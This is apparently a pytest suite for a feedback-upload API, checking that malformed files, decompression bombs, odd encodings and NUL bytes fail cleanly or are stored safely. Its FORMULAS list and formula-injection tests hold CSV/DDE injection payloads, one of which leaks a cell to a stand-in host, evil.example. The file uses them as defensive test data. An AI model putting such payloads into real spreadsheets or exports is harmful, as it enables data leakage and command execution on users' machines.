"""Hostile and broken uploads fail cleanly (a 4xx with a message, never a 500) or are stored as
inert text.

Formula injection: cells such as ``=HYPERLINK(...)`` or ``+cmd|...`` are kept verbatim as feedback
text. Neither the backend nor the frontend exports CSV/XLSX anywhere, and tracker pushes send plain
text to Jira/Azure/Asana/Linear issue fields (not spreadsheets), so there is no export to neutralise;
an export added later must prefix such cells (OWASP "CSV injection").
"""

from __future__ import annotations

import io
import zipfile

import pytest
from openpyxl import Workbook
from sqlalchemy import text

from app.core.config import get_settings
from app.features.feedback.tests.test_uploads import FEEDBACK, items_of, texts_of, upload, xlsx_bytes
from app.features.identity.tests.fixtures import auth_headers

FORMULAS = [
    '=HYPERLINK("http://evil.example/?leak="&A1,"Click for refund")',
    "+cmd|' /C calc'!A0",
    "-2+3+cmd|' /C notepad'!A0",
    "@SUM(1+9)*cmd|' /C calc'!A0",
    "=1+1 the export page is broken again and support never answers",
]


def _csv(rows: list[list[str]]) -> bytes:
    import csv

    buf = io.StringIO()
    csv.writer(buf).writerows(rows)
    return buf.getvalue().encode()


def _assert_clean_failure(resp, status: int = 422):
    assert resp.status_code == status, resp.text
    error = resp.json()["error"]
    assert error["code"] and error["message"]


def _no_items(db) -> bool:
    return db.execute(text("select count(*) from feedback_items")).scalar() == 0


# --- size ------------------------------------------------------------------------------------


def test_the_documented_upload_limit_is_50_mb_and_a_bigger_file_gets_413(client, project_setup, db, monkeypatch):
    assert get_settings().upload_max_bytes == 50 * 1024 * 1024
    monkeypatch.setattr(get_settings(), "upload_max_bytes", 1024 * 1024)

    resp = upload(client, project_setup, "notes.txt", b"x" * (1024 * 1024 + 1))

    _assert_clean_failure(resp, 413)
    assert resp.json()["error"] == {
        "code": "file_too_large", "message": "The file is larger than the 1 MB upload limit",
        "details": {"maxBytes": 1024 * 1024},
    }
    assert _no_items(db)


def test_a_file_exactly_at_the_limit_is_accepted(client, project_setup, monkeypatch):
    content = (FEEDBACK[0] + "\n").encode()
    monkeypatch.setattr(get_settings(), "upload_max_bytes", len(content))

    assert upload(client, project_setup, "notes.txt", content).status_code == 201


# --- broken and hostile archives -------------------------------------------------------------


def _zip(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buf.getvalue()


def test_an_xlsx_that_inflates_past_the_cap_is_rejected(client, project_setup, db):
    bomb = _zip({"[Content_Types].xml": b"<Types/>", "xl/worksheets/sheet1.xml": b"\x00" * (60 * 1024 * 1024)})
    assert len(bomb) < 1024 * 1024  # tiny on the wire

    resp = upload(client, project_setup, "survey.xlsx", bomb)

    _assert_clean_failure(resp)
    assert "too large" in resp.json()["error"]["message"]
    assert _no_items(db)


def test_an_xlsx_bomb_spread_over_many_members_is_rejected(client, project_setup):
    bomb = _zip({f"xl/media/blob{i}.bin": b"\x00" * (6 * 1024 * 1024) for i in range(10)})

    _assert_clean_failure(upload(client, project_setup, "survey.xlsx", bomb))


def test_an_xlsx_bomb_named_csv_is_caught_too(client, project_setup):
    bomb = _zip({"xl/worksheets/sheet1.xml": b"\x00" * (60 * 1024 * 1024)})

    _assert_clean_failure(upload(client, project_setup, "export.csv", bomb))


@pytest.mark.parametrize(
    "content",
    [
        pytest.param(b"PK\x03\x04" + b"\x00" * 64, id="zip-header-only"),
        pytest.param(b"not a spreadsheet at all, just text pretending", id="plain-text"),
        pytest.param(_zip({"hello.txt": b"no workbook parts in here"}), id="zip-without-a-workbook"),
        pytest.param(_zip({"[Content_Types].xml": b"<Types", "xl/workbook.xml": b"<workbook><broken"}), id="bad-xml"),
        pytest.param(None, id="truncated"),
    ],
)
def test_malformed_xlsx_files_fail_cleanly(client, project_setup, db, content):
    if content is None:
        whole = xlsx_bytes([["comment"], [FEEDBACK[0]]])
        content = whole[: len(whole) // 2]

    resp = upload(client, project_setup, "survey.xlsx", content)

    _assert_clean_failure(resp)
    assert "Excel file could not be read" in resp.json()["error"]["message"]
    assert _no_items(db)


def test_a_malformed_docx_fails_cleanly(client, project_setup):
    resp = upload(client, project_setup, "notes.docx", _zip({"word/document.xml": b"<w:document><broken"}))

    _assert_clean_failure(resp)


@pytest.mark.parametrize(
    "content",
    [b"%PDF-1.7\n" + b"\x00garbage" * 50, b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R >>"],
    ids=["garbage-body", "truncated"],
)
def test_a_malformed_pdf_fails_cleanly(client, project_setup, content):
    _assert_clean_failure(upload(client, project_setup, "notes.pdf", content))


@pytest.mark.parametrize("content", [b"[" * 100_000, b'{"a":' * 50_000 + b"1" + b"}" * 50_000], ids=["arrays", "objects"])
def test_deeply_nested_json_fails_cleanly(client, project_setup, content):
    _assert_clean_failure(upload(client, project_setup, "data.json", content))


# --- formula injection ---------------------------------------------------------------------------


def test_csv_formula_cells_are_stored_as_plain_text(client, project_setup, classifier_reply, db):
    classifier_reply(["comment"], context=["plan"])
    rows = [["comment", "plan"]] + [[f"{formula} - {FEEDBACK[i % 3]}", "=cmd|'/C calc'!A0"] for i, formula in enumerate(FORMULAS)]

    resp = upload(client, project_setup, "export.csv", _csv(rows))

    assert resp.status_code == 201, resp.text
    items = items_of(client, project_setup, resp.json()["id"])
    assert [i["text"] for i in items] == [r[0] for r in rows[1:]]
    assert {i["attributes"]["plan"] for i in items} == {"=cmd|'/C calc'!A0"}


def test_xlsx_formula_strings_are_text_and_real_formulas_are_never_evaluated(client, project_setup, classifier_reply):
    classifier_reply(["comment"])
    wb = Workbook()
    sheet = wb.active
    sheet.append(["comment"])
    sheet.append([f"{FORMULAS[0]} {FEEDBACK[0]}"])
    sheet["A2"].data_type = "s"  # a string that looks like a formula
    sheet.append(['=HYPERLINK("http://evil.example","x")'])  # a real formula: no cached value, so blank
    sheet.append([FEEDBACK[1]])
    buf = io.BytesIO()
    wb.save(buf)

    resp = upload(client, project_setup, "survey.xlsx", buf.getvalue())

    assert resp.status_code == 201, resp.text
    assert texts_of(client, project_setup, resp.json()["id"]) == [f"{FORMULAS[0]} {FEEDBACK[0]}", FEEDBACK[1]]


# --- long cells and odd encodings ------------------------------------------------------------------


def test_a_very_long_single_cell_is_kept_whole(client, project_setup, classifier_reply, fake_azure):
    classifier_reply(["comment"])
    long_comment = (FEEDBACK[1] + " ") * 20_000  # ~1.7 MB in one cell

    resp = upload(client, project_setup, "export.csv", _csv([["comment"], [long_comment], [FEEDBACK[0]]]))

    assert resp.status_code == 201, resp.text
    assert texts_of(client, project_setup, resp.json()["id"]) == [long_comment.strip(), FEEDBACK[0]]
    # The column classifier sees a sample, not the whole cell.
    [request] = fake_azure.requests
    assert len(request.content) < 200_000


def test_a_very_long_line_in_a_text_file_is_kept_whole(client, project_setup):
    line = (FEEDBACK[2] + " ") * 20_000

    resp = upload(client, project_setup, "notes.txt", line.encode())

    assert resp.status_code == 201, resp.text
    assert texts_of(client, project_setup, resp.json()["id"]) == [line.strip()]


def test_utf16_text_with_a_bom_decodes(client, project_setup, classifier_reply):
    """Excel's "Unicode text" export is UTF-16 with a byte-order mark."""
    classifier_reply(["comment"])

    txt = upload(client, project_setup, "notes.txt", "\n".join(FEEDBACK).encode("utf-16"))
    csv = upload(client, project_setup, "export.csv", _csv([["comment"], *([f] for f in FEEDBACK)]).decode().encode("utf-16"))

    assert txt.status_code == 201, txt.text
    assert texts_of(client, project_setup, txt.json()["id"]) == FEEDBACK
    assert csv.status_code == 201, csv.text
    assert texts_of(client, project_setup, csv.json()["id"]) == FEEDBACK


@pytest.mark.parametrize(
    "encode",
    [
        pytest.param(lambda s: s.encode("utf-16-le"), id="utf-16-le-without-bom"),
        pytest.param(lambda s: s.encode("utf-16-be"), id="utf-16-be-without-bom"),
        pytest.param(lambda s: s.encode("utf-8") + b"\xff\xfe\xfa invalid bytes", id="broken-utf-8"),
        pytest.param(lambda s: s.encode("shift_jis", errors="replace"), id="shift-jis"),
    ],
)
def test_text_in_other_encodings_never_fails_with_a_server_error(client, project_setup, db, encode):
    resp = upload(client, project_setup, "notes.txt", encode("\n".join(FEEDBACK)))

    assert resp.status_code in (201, 422), resp.text
    if resp.status_code == 201:
        stored = db.execute(text("select string_agg(text, '') from feedback_items")).scalar()
        assert "\x00" not in stored


@pytest.mark.parametrize(
    ("filename", "content"),
    [
        ("notes.txt", f"{FEEDBACK[0]}\x00 and more\n{FEEDBACK[1]}\n".encode()),
        ("export.csv", f"comment\n\"{FEEDBACK[0]}\x00\"\n\"{FEEDBACK[1]}\"\n".encode()),
        ("data.json", ('["' + FEEDBACK[0] + '\\u0000", "' + FEEDBACK[1] + '"]').encode()),
    ],
    ids=["txt", "csv", "json"],
)
def test_nul_characters_are_dropped_instead_of_breaking_the_insert(client, project_setup, classifier_reply, filename, content):
    """Postgres text can't hold U+0000; a stray NUL used to make the INSERT fail with a 500."""
    if filename.endswith(".csv"):
        classifier_reply(["comment"])

    resp = upload(client, project_setup, filename, content)

    assert resp.status_code == 201, resp.text
    stored = texts_of(client, project_setup, resp.json()["id"])
    assert stored[1] == FEEDBACK[1]
    assert "\x00" not in stored[0] and stored[0].startswith(FEEDBACK[0])


def test_nul_characters_in_pasted_feedback_are_dropped(client, project_setup):
    resp = client.post(
        f"{project_setup.url}/feedback-datasets",
        headers=auth_headers(project_setup.owner),
        json={"name": "Pasted", "items": [
            {"text": FEEDBACK[0] + "\u0000", "author": "a\u0000b", "attributes": {"pl\u0000an": "Pro\u0000"}},
            {"text": FEEDBACK[1]},
        ]},
    )

    assert resp.status_code == 201, resp.text
    first = items_of(client, project_setup, resp.json()["id"])[0]
    assert (first["text"], first["author"], first["attributes"]) == (FEEDBACK[0], "ab", {"plan": "Pro"})
